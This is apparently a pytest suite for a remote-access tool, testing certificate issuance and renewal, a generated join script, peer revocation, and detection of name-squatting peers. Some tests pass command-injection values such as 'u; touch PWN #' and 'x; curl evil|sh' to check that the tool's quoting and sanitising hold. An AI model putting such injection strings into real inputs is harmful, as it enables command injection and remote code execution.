def test_caa_is_written_once_and_left_alone_when_right(monkeypatch):
    calls = _fake_cloudflare(
        monkeypatch, [{"id": "old", "data": {"flags": 0, "tag": "issue", "value": "x"}}]
    )
    assert RemotePublicCertificate.ensure_caa("remote.example.org", [ACCOUNT])
    writes = [(m, p) for m, p, _ in calls if m != "GET"]
    assert writes == [
        ("POST", "/zones/z1/dns_records"),
        ("POST", "/zones/z1/dns_records"),
        ("DELETE", "/zones/z1/dns_records/old"),
    ]
    assert all(
        b["name"] == "remote.example.org" and b["type"] == "CAA" for m, _, b in calls if m == "POST"
    )
    right = [
        {"id": f"r{i}", "data": d}
        for i, d in enumerate(RemotePublicCertificate.caa_records([ACCOUNT]))
    ]
    calls = _fake_cloudflare(monkeypatch, right)
    assert RemotePublicCertificate.ensure_caa("remote.example.org", [ACCOUNT])
    assert all(m == "GET" for m, _, _ in calls)


def test_a_token_others_may_read_is_refused(caplog):
    from dreamference.node.service_key import set_windows_acl

    path = _token()
    assert RemotePublicCertificate.token() == "cf-secret-token"
    path.chmod(0o644)
    set_windows_acl(path, private=False)
    assert RemotePublicCertificate.token() is None
    assert f"chmod 600 {remote_settings.CLOUDFLARE_TOKEN_FILE}" in caplog.text
    assert "cf-secret-token" not in caplog.text


def test_obtain_without_a_token_runs_nothing(monkeypatch):
    monkeypatch.setattr(
        RemotePublicCertificate, "_run", classmethod(lambda cls, *a, **k: pytest.fail("ran lego"))
    )
    assert not RemotePublicCertificate.obtain(BOX)


def test_obtain_registers_sets_caa_then_runs_lego_with_the_renewal_window(monkeypatch):
    _token()
    binary = RemotePublicCertificate.folder() / "bin" / "lego"
    monkeypatch.setattr(RemotePublicCertificate, "lego", classmethod(lambda cls: binary))
    order = []

    def run(cls, argv, env=None, timeout=600):
        order.append(argv[1])
        assert env["CF_DNS_API_TOKEN_FILE"] and "cf-secret-token" not in json.dumps(env)
        if argv[1] == "accounts":
            _account()
        else:
            assert argv[argv.index("--domains") + 1] == BOX
            assert argv[argv.index("--renew-days") + 1] == "30"
            certificate, key = RemotePublicCertificate.files(BOX)
            certificate.parent.mkdir(parents=True, exist_ok=True)
            certificate.write_text("crt", encoding="utf-8")
            key.write_text("key", encoding="utf-8")
        return _done(argv)

    monkeypatch.setattr(RemotePublicCertificate, "_run", classmethod(run))
    caa = []
    monkeypatch.setattr(
        RemotePublicCertificate,
        "ensure_caa",
        classmethod(lambda cls, d, urls: caa.append((d, urls)) or True),
    )
    assert RemotePublicCertificate.obtain(BOX)
    assert order == ["accounts", "run"] and caa == [(BOX, [ACCOUNT])]
    assert RemotePublicCertificate.obtain(BOX) and order[2:] == ["run"], "registered once"


@needs_openssl
def test_serving_restarts_the_control_plane_and_waits_for_the_new_leaf(monkeypatch):
    RemoteCertificateAuthority.ensure(BOX)
    certificate, key = RemoteCertificateAuthority.issue("control-plane", [BOX])
    der = ssl.PEM_cert_to_DER_cert(certificate.read_text(encoding="utf-8"))
    monkeypatch.setattr(RemoteControlPlane, "running", classmethod(lambda cls: True))
    restarts = []
    monkeypatch.setattr(
        RemoteControlPlane, "restart", classmethod(lambda cls: restarts.append(1) or True)
    )
    served = iter([None, b"old", der])
    monkeypatch.setattr(
        RemotePublicCertificate, "_served_der", classmethod(lambda cls, h, p, n: next(served))
    )
    monkeypatch.setattr("dreamference.remote.remote_public_certificate.RELOAD_POLL_S", 0)
    assert RemotePublicCertificate.serve(
        BOX, certificate.read_text(encoding="utf-8"), key.read_text(encoding="utf-8")
    )
    assert restarts == [1]
    crt, tls_key = RemotePublicCertificate.served_files()
    # Windows has no POSIX mode bits: the key's 0600 is checked only where chmod means something.
    assert sys.platform == "win32" or oct(tls_key.stat().st_mode & 0o777) == "0o600"
    assert crt.read_text(encoding="utf-8") == certificate.read_text(encoding="utf-8")
    monkeypatch.setattr(
        RemotePublicCertificate, "_served_der", classmethod(lambda cls, h, p, n: b"old")
    )
    monkeypatch.setattr("dreamference.remote.remote_public_certificate.RELOAD_WAIT_S", 0.05)
    assert not RemotePublicCertificate.serve(
        BOX, certificate.read_text(encoding="utf-8"), key.read_text(encoding="utf-8")
    )


def test_the_restart_keeps_the_container_as_it_is(monkeypatch):
    seen = []
    monkeypatch.setattr(
        RemoteControlPlane,
        "_run",
        classmethod(lambda cls, argv, timeout=300: seen.append(argv) or _done(argv)),
    )
    assert RemoteControlPlane.restart()
    assert seen == [["docker", "restart", "-t", "10", "dreamference-remote"]]


@needs_openssl
def test_fingerprint_and_description_read_the_leaf(monkeypatch):
    RemoteCertificateAuthority.ensure(BOX)
    certificate, _ = RemoteCertificateAuthority.issue("control-plane", [BOX])
    chain = certificate.read_text(
        encoding="utf-8"
    ) + RemoteCertificateAuthority.ca_certificate().read_text(encoding="utf-8")
    leaf = hashlib.sha256(
        ssl.PEM_cert_to_DER_cert(certificate.read_text(encoding="utf-8"))
    ).hexdigest()
    assert RemotePublicCertificate.fingerprint(chain) == leaf
    assert RemotePublicCertificate.fingerprint(certificate) == leaf
    assert RemotePublicCertificate.fingerprint("nothing") is None
    facts = RemotePublicCertificate.describe(certificate)
    assert facts["issuer"] == "Ragon Ragon node CA" and 800 < facts["days"] <= 825


@needs_openssl
def test_with_the_public_certificate_443_must_serve_exactly_the_installed_leaf(monkeypatch):
    RemoteCertificateAuthority.ensure(BOX)
    ca = RemoteCertificateAuthority.ca_certificate()
    certificate, key = RemoteCertificateAuthority.issue("control-plane", [BOX])
    # The node's CA stands in for the system store here.
    monkeypatch.setenv("SSL_CERT_FILE", str(ca))
    leaf = RemotePublicCertificate.fingerprint(certificate)
    port = _one_connection_server(certificate, key)
    assert RemoteBox._handshake("127.0.0.1", port, BOX, None, expected=leaf) == "verified"
    port = _one_connection_server(certificate, key)
    assert RemoteBox._handshake("127.0.0.1", port, BOX, None, expected="0" * 64) == "foreign"


def _public_set_up():
    _set_up()
    record = RemoteSettings.read()
    record["public_certificate"] = True
    RemoteSettings.write(record)


def test_a_staging_certificate_is_never_served(monkeypatch, capsys):
    _set_up()
    monkeypatch.setattr(
        RemotePublicCertificate, "obtain", classmethod(lambda cls, d, staging=False: staging)
    )
    monkeypatch.setattr(
        RemotePublicCertificate,
        "describe",
        classmethod(lambda cls, c: {"issuer": "(STAGING)", "days": 63}),
    )
    monkeypatch.setattr(
        RemotePublicCertificate, "serve", classmethod(lambda cls, *a: pytest.fail("served"))
    )
    monkeypatch.setattr(
        RemotePublicCertificate, "install_timer", classmethod(lambda cls: pytest.fail("timer"))
    )
    assert RemoteAccess.certificate_issue(staging=True) == 0
    assert not RemoteSettings.public_certificate()


def test_issuing_serves_records_and_arms_the_timer(monkeypatch):
    _set_up()
    steps = []
    monkeypatch.setattr(
        RemotePublicCertificate, "obtain", classmethod(lambda cls, d, staging=False: True)
    )
    monkeypatch.setattr(
        RemotePublicCertificate,
        "describe",
        classmethod(lambda cls, c: {"issuer": "Let's Encrypt E8", "days": 63}),
    )
    monkeypatch.setattr(RemotePublicCertificate, "due", classmethod(lambda cls, d: True))
    monkeypatch.setattr(
        RemotePublicCertificate,
        "install",
        classmethod(lambda cls, d: steps.append("install") or True),
    )
    monkeypatch.setattr(
        RemotePublicCertificate,
        "install_timer",
        classmethod(lambda cls: steps.append("timer") or True),
    )
    assert RemoteAccess.certificate_issue() == 0
    assert steps == ["install", "timer"] and RemoteSettings.public_certificate()


def test_renewal_restarts_only_for_a_new_certificate(monkeypatch):
    monkeypatch.setattr(
        RemotePublicCertificate,
        "obtain",
        classmethod(lambda cls, d, staging=False: pytest.fail("lego")),
    )
    _set_up()
    assert RemoteAccess.certificate_renew() == 0, "no public certificate: nothing to renew"
    _public_set_up()
    installs = []
    due = [False]
    monkeypatch.setattr(
        RemotePublicCertificate, "obtain", classmethod(lambda cls, d, staging=False: True)
    )
    monkeypatch.setattr(RemotePublicCertificate, "due", classmethod(lambda cls, d: due[0]))
    monkeypatch.setattr(
        RemotePublicCertificate, "describe", classmethod(lambda cls, c: {"issuer": "x", "days": 50})
    )
    monkeypatch.setattr(
        RemotePublicCertificate, "install", classmethod(lambda cls, d: installs.append(d) or True)
    )
    assert RemoteAccess.certificate_renew() == 0 and installs == []
    due[0] = True
    assert RemoteAccess.certificate_renew() == 0 and installs == [BOX]


def test_remote_access_renew_control_plane_stops_at_the_first_failure(monkeypatch):
    _public_set_up()
    calls = []
    monkeypatch.setattr(
        RemotePublicCertificate,
        "obtain",
        classmethod(lambda cls, d, staging=False: calls.append(("obtain", d)) or False),
    )
    assert not RemoteAccess._renew_control_plane(BOX) and calls == [("obtain", BOX)]
    calls.clear()
    monkeypatch.setattr(
        RemotePublicCertificate,
        "obtain",
        classmethod(lambda cls, d, staging=False: calls.append(("obtain", d)) or True),
    )
    monkeypatch.setattr(
        RemotePublicCertificate,
        "due",
        classmethod(lambda cls, d: calls.append(("due", d)) or False),
    )
    monkeypatch.setattr(
        RemotePublicCertificate,
        "describe",
        classmethod(lambda cls, c: calls.append(("describe", c)) or {"issuer": "x", "days": 50}),
    )
    assert RemoteAccess._renew_control_plane(BOX) and calls == [
        ("obtain", BOX),
        ("due", BOX),
        ("describe", RemotePublicCertificate.files(BOX)[0]),
    ]
    calls.clear()
    monkeypatch.setattr(
        RemotePublicCertificate,
        "due",
        classmethod(lambda cls, d: calls.append(("due", d)) or True),
    )
    monkeypatch.setattr(
        RemotePublicCertificate,
        "install",
        classmethod(lambda cls, d: calls.append(("install", d)) or False),
    )
    assert not RemoteAccess._renew_control_plane(BOX) and calls == [
        ("obtain", BOX),
        ("due", BOX),
        ("install", BOX),
    ]


def test_off_serves_the_node_ca_again_and_stops_renewing(monkeypatch):
    _public_set_up()
    RemoteSettings.write_private("certs/control-plane.crt", "node-crt")
    RemoteSettings.write_private("certs/control-plane.key", "node-key")
    seen = []
    monkeypatch.setattr(
        RemotePublicCertificate, "remove_timer", classmethod(lambda cls: seen.append("timer"))
    )
    monkeypatch.setattr(
        RemotePublicCertificate,
        "serve",
        classmethod(lambda cls, d, c, k: seen.append((d, c, k)) or True),
    )
    assert RemoteAccess.certificate_off() == 0
    assert (
        seen == ["timer", (BOX, "node-crt", "node-key")] and not RemoteSettings.public_certificate()
    )


def test_a_setup_rerun_keeps_the_public_certificate_in_front(monkeypatch):
    _public_set_up()
    certificate, key = RemotePublicCertificate.files(BOX)
    certificate.parent.mkdir(parents=True, exist_ok=True)
    certificate.write_text("public-crt", encoding="utf-8")
    key.write_text("public-key", encoding="utf-8")
    node = (
        RemoteSettings.write_private("certs/c.crt", "node-crt"),
        RemoteSettings.write_private("certs/c.key", "node-key"),
    )
    written = {}
    monkeypatch.setattr(
        RemoteControlPlane,
        "write_files",
        classmethod(lambda cls, d, s, k, c, key: written.update(c=c, key=key)),
    )
    monkeypatch.setattr(RemoteAccess, "_control_plane_token", classmethod(lambda cls, d, n: "tok"))
    run = {"dns_name": BOX, "secret": "s", "node_id": NODE_ID, "control": node}
    assert RemoteAccess._stage_control_plane(run)
    assert written == {"c": "public-crt", "key": "public-key"}


def test_the_renewal_timer_is_daily_in_the_batch_slice():
    units = RemotePublicCertificate.timer_units()
    service = units["ragon-remote-certificate.service"]
    assert "ExecStart=%h/.local/bin/ragon-admin remote certificate renew" in service
    assert "Slice=ragon-batch.slice" in service and "Type=oneshot" in service
    assert "OnCalendar=" in units["ragon-remote-certificate.timer"]


def test_status_names_the_public_certificate_and_its_timer(monkeypatch, capsys):
    _public_set_up()
    monkeypatch.setattr(
        RemoteBox,
        "unit_states",
        classmethod(lambda cls, d, ssh_to=None: {"haproxy": "active", "relay": "active"}),
    )
    monkeypatch.setattr(RemoteTunnel, "state", classmethod(lambda cls: "active"))
    monkeypatch.setattr(RemoteControlPlane, "running", classmethod(lambda cls: True))
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: PEERS))
    monkeypatch.setattr(
        RemoteBox,
        "check_public_port",
        classmethod(lambda cls, d, ca: {"own": "verified", "other": "closed"}),
    )
    monkeypatch.setattr(
        RemotePublicCertificate,
        "describe",
        classmethod(lambda cls, c: {"issuer": "Let's Encrypt E8", "days": 63}),
    )
    timer = ["active"]
    monkeypatch.setattr(RemotePublicCertificate, "timer_state", classmethod(lambda cls: timer[0]))
    assert RemoteAccess.status() == 0
    out = capsys.readouterr().out
    assert (
        "Public cert: Let's Encrypt E8, valid 63 more days" in out and "Renewal:    active" in out
    )
    timer[0] = "inactive"
    assert RemoteAccess.status() == 1, "nothing renews it"


@pytest.fixture
def standin_remote_join(tmp_path):
    """Run the join script with stand-ins for privileged and network commands."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    log = tmp_path / "calls.log"
    home = tmp_path / "home"
    home.mkdir()
    stubs = {
        "curl": 'echo "curl $*" >> "$LOG"; while [ $# -gt 0 ]; do [ "$1" = -o ] && out=$2; shift; done; : > "$out"',
        "sha256sum": 'cat >/dev/null; echo "sha256sum" >> "$LOG"',
        "tar": 'echo "tar $*" >> "$LOG"; touch "${@: -2:1}/netbird" 2>/dev/null; true',
        "install": 'echo "install $*" >> "$LOG"',
        "systemctl": 'echo "systemctl $*" >> "$LOG"',
        "apt-get": 'echo "apt-get $*" >> "$LOG"',
        "update-ca-certificates": 'echo "update-ca" >> "$LOG"',
        "chown": "true",
        "getent": f'echo "u:x:1:1::{home}:/bin/bash"',
        "sshd": "true",
        "netbird": 'echo "netbird $*" >> "$LOG"; case "$1" in version) echo 0.0.1;; '
        'status) echo "Management: Connected";; up) cat "${@: -3:1}" >> "$LOG.key";; esac',
    }
    for name, body in stubs.items():
        stub = bin_dir / name
        stub.write_text(f"#!/bin/bash\n{body}\n", encoding="utf-8")
        stub.chmod(0o755)
    bundle = {
        "management_url": "https://remote.example.org:443",
        "setup_key": "SECRET-KEY-2",
        "overlay_name": "ragon-ab.netbird.selfhosted",
        "ca": "",
    }
    script = tmp_path / "join.sh"
    script.write_text(
        RemoteJoinScript.script(bundle, peer="house-2", ssh_user="owner"), encoding="utf-8"
    )
    env = {
        "PATH": f"{bin_dir}:/usr/bin:/bin",
        "LOG": str(log),
        "SUDO_USER": "owner",
    }
    result = subprocess.run(
        ["bash", "-c", f"id() {{ echo 0; }}; export -f id; bash {script}"],
        env=env,
        capture_output=True,
        text=True,
        encoding="utf-8",
        check=False,
    )
    return result, log.read_text(encoding="utf-8"), home


@pytest.mark.skipif(
    sys.platform == "win32", reason="RemoteJoinScript generates a Linux bash join script"
)
def test_the_join_script_runs_against_stand_in_commands_and_never_shows_the_key(
    standin_remote_join,
):
    result, calls, home = standin_remote_join
    assert result.returncode == 0, result.stderr
    assert "SECRET-KEY-2" not in calls + result.stdout + result.stderr
    assert "--management-url https://remote.example.org:443" in calls
    assert "--hostname house-2" in calls and "--setup-key-file" in calls
    assert "/netbird_0.80.0_linux_" in calls and "sha256sum" in calls  # the archive was checked
    config = (home / ".ssh" / "config").read_text(encoding="utf-8")
    assert "Host gx10-remote" in config and "HostName ragon-ab.netbird.selfhosted" in config
    assert "User owner" in config


@pytest.mark.skipif(
    sys.platform == "win32", reason="RemoteJoinScript generates a Linux bash join script"
)
def test_the_join_script_explains_the_relay_port_after_management_connects(standin_remote_join):
    result, _, _ = standin_remote_join
    assert result.returncode == 0, result.stderr
    assert "Management: Connected" in result.stdout
    assert "outbound TCP 33080" in result.stdout


# -- refusals and failures of the commands ----------------------------------------------------------


def _plane(monkeypatch, peers=PEERS, deleted=None, delete_ok=True):
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: peers))
    monkeypatch.setattr(
        RemoteControlPlane,
        "delete_peer",
        classmethod(
            lambda cls, d, t, p: (deleted if deleted is not None else []).append(p) or delete_ok
        ),
    )


def test_revoke_and_peers_need_remote_access_set_up(monkeypatch, capsys):
    _plane(monkeypatch)
    assert RemoteAccess.revoke("laptop") == 3
    assert RemoteAccess.peers() == 3
    assert capsys.readouterr().out.count("not set up") == 2
    RemoteSettings.write({"dns_name": BOX})
    assert RemoteAccess.peers() == 3, "no admin token yet"


def test_revoke_and_peers_report_a_management_that_does_not_answer(monkeypatch, capsys):
    _set_up()
    _plane(monkeypatch, peers=None)
    assert RemoteAccess.revoke("laptop") == 1
    assert RemoteAccess.peers() == 1
    assert capsys.readouterr().out.count("Management did not answer") == 2


def test_revoke_with_no_match_deletes_nothing_and_lists_the_peers(monkeypatch, capsys):
    _set_up()
    deleted = []
    _plane(monkeypatch, deleted=deleted)
    assert RemoteAccess.revoke("nobody") == 1 and deleted == []
    out = capsys.readouterr().out
    assert "No peer" in out and "laptop-2" in out


def test_revoke_says_so_when_management_refuses_the_deletion(monkeypatch, capsys):
    _set_up()
    _plane(monkeypatch, delete_ok=False)
    assert RemoteAccess.revoke("laptop-2") == 1
    assert "refused to delete" in capsys.readouterr().out


def test_peers_prints_one_line_each_sorted_by_name(monkeypatch, capsys):
    _set_up()
    _plane(monkeypatch)
    assert RemoteAccess.peers() == 0
    lines = capsys.readouterr().out.splitlines()
    assert [line.split()[0] for line in lines] == ["laptop", "laptop-2", f"ragon-{NODE_ID}"]
    assert "last seen t" in lines[1] and "connected" in lines[0]


def test_a_peer_with_missing_fields_is_listed_not_a_raise():
    assert RemoteAccess.peer_lines([{"id": "p"}, {}]) != []


def test_remove_declined_changes_nothing(monkeypatch, capsys):
    _set_up()
    monkeypatch.setattr(RemoteAccess, "_confirm", classmethod(lambda cls, q: False))
    monkeypatch.setattr(
        RemoteBox, "remove", classmethod(lambda cls, *a, **k: pytest.fail("removed the box"))
    )
    assert RemoteAccess.remove() == 1
    assert RemoteSettings.read() is not None and "Nothing changed" in capsys.readouterr().out


def test_remove_answered_by_end_of_input_changes_nothing(monkeypatch):
    _set_up()

    def eof(prompt):
        raise EOFError

    monkeypatch.setattr("builtins.input", eof)
    monkeypatch.setattr(
        RemoteBox, "remove", classmethod(lambda cls, *a, **k: pytest.fail("removed the box"))
    )
    assert RemoteAccess.remove() == 1


def test_remove_with_nothing_set_up_is_a_quiet_success(capsys):
    assert RemoteAccess.remove(yes=True) == 0
    assert "not set up" in capsys.readouterr().out


def test_remove_fails_when_the_box_cannot_be_cleaned_but_still_removes_the_tunnel(monkeypatch):
    _set_up()
    calls = []
    monkeypatch.setattr(RemoteBox, "remove", classmethod(lambda cls, d, ssh_to=None: False))
    monkeypatch.setattr(RemoteTunnel, "remove", classmethod(lambda cls: calls.append("tunnel")))
    assert RemoteAccess.remove(yes=True) == 1 and calls == ["tunnel"]


@pytest.mark.parametrize("failing", ["stop", "leave"])
def test_a_purge_whose_control_plane_or_overlay_stays_is_not_reported_removed(
    monkeypatch, capsys, failing
):
    _set_up()
    monkeypatch.setattr(RemoteAccess, "_advertise", classmethod(lambda cls, name: None))
    monkeypatch.setattr(RemoteBox, "remove", classmethod(lambda cls, d, ssh_to=None: True))
    monkeypatch.setattr(RemoteTunnel, "remove", classmethod(lambda cls: None))
    monkeypatch.setattr(RemoteControlPlane, "stop", classmethod(lambda cls: failing != "stop"))
    monkeypatch.setattr(RemoteNodePeer, "leave", classmethod(lambda cls, yes: failing != "leave"))
    monkeypatch.setattr(RemoteControlPlane, "remove_proxy", classmethod(lambda cls: None))
    monkeypatch.setattr(RemotePublicCertificate, "remove_timer", classmethod(lambda cls: None))
    assert RemoteAccess.remove(purge=True, yes=True) == 1
    assert "✅" not in capsys.readouterr().out


def test_a_summary_names_the_tunnel_only_when_set_up(monkeypatch):
    assert RemoteAccess.summary() == {"set_up": False}
    _set_up()
    monkeypatch.setattr(RemoteTunnel, "state", classmethod(lambda cls: "active"))
    summary = RemoteAccess.summary()
    assert summary["set_up"] is True and summary["tunnel"] == "active"
    assert summary["dns_name"] == BOX and summary["box_only"] is False


def test_a_bundle_file_is_not_made_when_management_mints_no_key(monkeypatch, tmp_path, capsys):
    _bundle_file_ready(monkeypatch)
    monkeypatch.setattr(RemoteControlPlane, "setup_key", classmethod(lambda cls, *a, **k: None))
    target = tmp_path / "bundle.json"
    assert RemoteAccess.bundle_file(str(target)) == 1
    assert not target.exists()


def test_a_bundle_file_that_appears_while_minting_is_not_overwritten(monkeypatch, tmp_path, capsys):
    _bundle_file_ready(monkeypatch)
    target = tmp_path / "bundle.json"

    def racing_key(cls, *a, **k):
        target.write_text("someone else's", encoding="utf-8")
        return "SECRET-KEY-1"

    monkeypatch.setattr(RemoteControlPlane, "setup_key", classmethod(racing_key))
    assert RemoteAccess.bundle_file(str(target)) == 1
    assert target.read_text(encoding="utf-8") == "someone else's"
    assert "SECRET-KEY-1" not in capsys.readouterr().out


def test_a_code_needs_remote_access_set_up_and_listens_on_nothing(monkeypatch, capsys):
    monkeypatch.setattr(
        RemoteEnrolment, "serve", classmethod(lambda cls, *a, **k: pytest.fail("listened"))
    )
    assert RemoteAccess.code() == 3
    assert "not set up" in capsys.readouterr().out


def _code_ready(monkeypatch, outcome):
    _set_up()
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: NODE_ID))

    def serve(cls, code, mint, *, tls):
        if isinstance(outcome, BaseException):
            raise outcome
        return outcome

    monkeypatch.setattr(RemoteEnrolment, "serve", classmethod(serve))


@pytest.mark.parametrize(
    "outcome, status, words",
    [
        ("enrolled:laptop", 0, "laptop has its bundle"),
        ("withdrawn", 1, "ten wrong attempts"),
        ("expired", 1, "expired"),
        ("older-client", 1, "Update Ragon on the client"),
        (KeyboardInterrupt(), 1, "withdrawn"),
        (OSError("address in use"), 1, "Could not listen"),
    ],
)
def test_a_code_ends_with_a_status_and_a_word_for_every_outcome(
    monkeypatch, capsys, outcome, status, words
):
    _code_ready(monkeypatch, outcome)
    assert RemoteAccess.code() == status
    assert words in capsys.readouterr().out


def test_a_pairing_certificate_oserror_is_not_reported_as_a_port_failure(monkeypatch, capsys):
    """#1655: an OSError while building the pairing certificate is named for what failed."""
    _code_ready(monkeypatch, "enrolled:laptop")

    def broken_tls(_cls):
        raise OSError("temporary directory unavailable")

    monkeypatch.setattr(RemoteEnrolment, "pairing_tls", classmethod(broken_tls))
    monkeypatch.setattr(
        RemoteEnrolment, "serve", classmethod(lambda cls, *a, **k: pytest.fail("listened"))
    )
    assert RemoteAccess.code() == 1
    said = capsys.readouterr().out
    assert "pairing certificate" in said and "temporary directory unavailable" in said
    assert "Could not listen on port" not in said


def test_remote_code_prints_a_grouped_case_insensitive_pairing_code(monkeypatch, capsys):
    """#1655: the hand-typed pairing code is shorter, grouped and case-insensitive."""
    _code_ready(monkeypatch, "enrolled:laptop")
    assert RemoteAccess.code() == 0
    said = capsys.readouterr().out
    pattern = r"\d{4}-\d{4}\.(?:[a-z2-7]{4}-){6}[a-z2-7]{2}"
    shown = re.search(r"Code:\s+(\S+)", said)
    command = re.search(r"ragon node remote join --code\s+(\S+)", said)
    assert shown is not None and command is not None
    assert shown.group(1) == command.group(1)
    assert re.fullmatch(pattern, shown.group(1)), shown.group(1)


@pytest.mark.skipif(
    sys.platform == "win32", reason="RemoteJoinScript generates a Linux bash join script"
)
def test_a_value_that_holds_another_placeholder_stays_inside_its_quotes(tmp_path):
    bundle = {
        "management_url": "https://remote.example.org:443",
        "setup_key": "k@PEER@",
        "overlay_name": "ragon-ab.netbird.selfhosted",
        "ca": "",
    }
    script = RemoteJoinScript.script(bundle, peer="p@SSH_USER@", ssh_user="u; touch PWN #")
    assignments = [line for line in script.splitlines() if re.match(r"(KEY|PEER|SSH_USER)=", line)]
    probe = "\n".join([*assignments, 'printf "%s\\n" "$KEY" "$PEER" "$SSH_USER"'])

    done = subprocess.run(
        ["bash", "-c", probe], cwd=tmp_path, capture_output=True, text=True, check=False
    )

    assert not (tmp_path / "PWN").exists()
    assert done.stdout.splitlines() == ["k@PEER@", "p@SSH_USER@", "u; touch PWN #"]


def test_remote_box_run_decodes_output_and_reports_a_missing_binary(monkeypatch):
    seen = {}

    def fake_run(argv, **kwargs):
        seen.update(kwargs)
        return subprocess.CompletedProcess(argv, 3, b"out\xff", b"err")

    monkeypatch.setattr(subprocess, "run", fake_run)
    done = RemoteBox._run(["x"], input_bytes=b"in", timeout=5)

    assert (done.returncode, done.stdout, done.stderr) == (3, "out�", "err")
    assert seen["input"] == b"in" and seen["timeout"] == 5

    def missing(argv, **kwargs):
        raise FileNotFoundError("no such binary")

    monkeypatch.setattr(subprocess, "run", missing)
    failed = RemoteBox._run(["x"])

    assert failed.returncode == 127
    assert "no such binary" in failed.stderr


def _squat_setup(monkeypatch, peers):
    _set_up()
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: NODE_ID))
    monkeypatch.setattr(
        RemoteBox,
        "unit_states",
        classmethod(lambda cls, d, ssh_to=None: {"haproxy": "active", "relay": "active"}),
    )
    monkeypatch.setattr(RemoteTunnel, "state", classmethod(lambda cls: "active"))
    monkeypatch.setattr(RemoteControlPlane, "running", classmethod(lambda cls: True))
    monkeypatch.setattr(RemoteControlPlane, "peers", classmethod(lambda cls, d, t: peers))
    port = {"own": "verified", "other": "closed"}
    monkeypatch.setattr(RemoteBox, "check_public_port", classmethod(lambda cls, d, ca: dict(port)))


@pytest.mark.parametrize("prefix", ["ragon-", "mightling-"])
def test_status_and_peers_flag_another_peer_holding_either_label(monkeypatch, capsys, prefix):
    squatter = {"id": "s", "name": "evil", "dns_label": f"{prefix}{NODE_ID}.netbird.selfhosted."}
    _squat_setup(monkeypatch, [*PEERS, squatter])
    warning = (
        "evil claims this node's name; revoke it: ragon-admin remote revoke "
        f"{prefix}{NODE_ID}.netbird.selfhosted."
    )
    assert RemoteAccess.status() == 1
    assert warning in capsys.readouterr().out
    assert RemoteAccess.peers() == 0
    assert warning in capsys.readouterr().out


def test_no_flag_when_no_other_peer_holds_a_label(monkeypatch, capsys):
    other = {"id": "o", "name": "x", "dns_label": f"ragon-{NODE_ID}-1.netbird.selfhosted"}
    _squat_setup(monkeypatch, [*PEERS, other])
    assert RemoteAccess.status() == 0
    assert RemoteAccess.peers() == 0
    assert "claims this node's name" not in capsys.readouterr().out


def _label(prefix, domain="netbird.selfhosted."):
    return f"{prefix}{NODE_ID}.{domain}"


def _warnings(capsys):
    return [line for line in capsys.readouterr().out.splitlines() if "claims this node" in line]


def test_with_both_labels_present_only_the_one_the_node_does_not_hold_is_flagged(
    monkeypatch, capsys
):
    own = {"id": "a", "name": f"ragon-{NODE_ID}", "dns_label": _label("ragon-")}
    legacy = {"id": "b", "name": f"mightling-{NODE_ID}", "dns_label": _label("mightling-")}
    _squat_setup(monkeypatch, [own, legacy])
    assert RemoteAccess.status() == 1
    assert _warnings(capsys) == [
        f"mightling-{NODE_ID} claims this node's name; revoke it: ragon-admin remote revoke "
        f"{_label('mightling-')}"
    ]
    # The reverse: the node holds the legacy label.
    RemoteSettings.write(
        {**RemoteSettings.read(), "overlay_name": f"mightling-{NODE_ID}.netbird.selfhosted"}
    )
    assert RemoteAccess.peers() == 0
    assert [w.split()[0] for w in _warnings(capsys)] == [f"ragon-{NODE_ID}"]


def test_a_hostname_of_the_nodes_name_does_not_make_a_squatter_the_nodes_own_peer(
    monkeypatch, capsys
):
    own = {"id": "a", "name": "node", "dns_label": _label("ragon-")}
    squatter = {"id": "s", "name": f"mightling-{NODE_ID}", "dns_label": _label("mightling-")}
    _squat_setup(monkeypatch, [own, squatter])
    assert RemoteAccess.status() == 1
    lines = _warnings(capsys)
    assert len(lines) == 1 and lines[0].startswith(f"mightling-{NODE_ID} claims")
    assert lines[0].endswith(_label("mightling-"))


def test_without_a_confirmed_node_peer_any_peer_on_the_label_is_flagged(monkeypatch, capsys):
    node = {"id": "a", "name": "node", "dns_label": f"ragon-{NODE_ID}-abc.netbird.selfhosted"}
    squatter = {"id": "s", "name": "evil", "dns_label": _label("ragon-")}
    _squat_setup(monkeypatch, [node, squatter])
    RemoteSettings.write({**RemoteSettings.read(), "node_peer": False})
    assert RemoteAccess.status() == 1
    lines = _warnings(capsys)
    assert len(lines) == 1 and lines[0].startswith("evil claims")


def test_a_record_without_a_domain_uses_the_default_overlay_domain(monkeypatch):
    squatter = {"id": "s", "name": "evil", "dns_label": _label("ragon-")}
    record = {"overlay_name": "x", "node_peer": True}
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: NODE_ID))
    assert RemoteAccess.squatters([squatter], record) == [("evil", _label("ragon-"))]


def test_an_upper_case_label_and_a_nameless_squatter_are_flagged_by_label(monkeypatch, capsys):
    upper = {"id": "s", "dns_label": " " + _label("MIGHTLING-").upper() + " "}
    _squat_setup(monkeypatch, [*PEERS, upper])
    assert RemoteAccess.status() == 1
    lines = _warnings(capsys)
    label = _label("mightling-")
    assert lines == [
        f"{label} claims this node's name; revoke it: ragon-admin remote revoke {label}"
    ]


def test_the_flag_command_is_the_label_never_the_raw_name(monkeypatch, capsys):
    bad = ["x; curl evil|sh", "\x1b[31mred\x1b[0m\nrevoke me"]
    squatters = [
        {"id": str(n), "name": name, "dns_label": _label("ragon-" if n else "mightling-")}
        for n, name in enumerate(bad)
    ]
    own = {"id": "o", "name": "node", "dns_label": "ragon-other.netbird.selfhosted"}
    _squat_setup(monkeypatch, [own, *squatters])
    RemoteSettings.write(
        {**RemoteSettings.read(), "overlay_name": "ragon-other.netbird.selfhosted"}
    )
    monkeypatch.setattr(RemoteAccess, "_node_id", classmethod(lambda cls: NODE_ID))
    assert RemoteAccess.status() == 1
    out = capsys.readouterr().out
    assert "\x1b" not in out
    lines = [line for line in out.splitlines() if "claims this node" in line]
    assert len(lines) == 2
    for line in lines:
        command = line.split("revoke it: ")[1]
        assert command.split() == ["ragon-admin", "remote", "revoke", command.split()[-1]]
        assert all(c.isalnum() or c in "-." for c in command.split()[-1])


def test_the_suggested_revoke_argument_is_accepted_by_revoke(monkeypatch, capsys):
    copied = {"id": "c", "name": "laptop", "dns_label": _label("mightling-")}
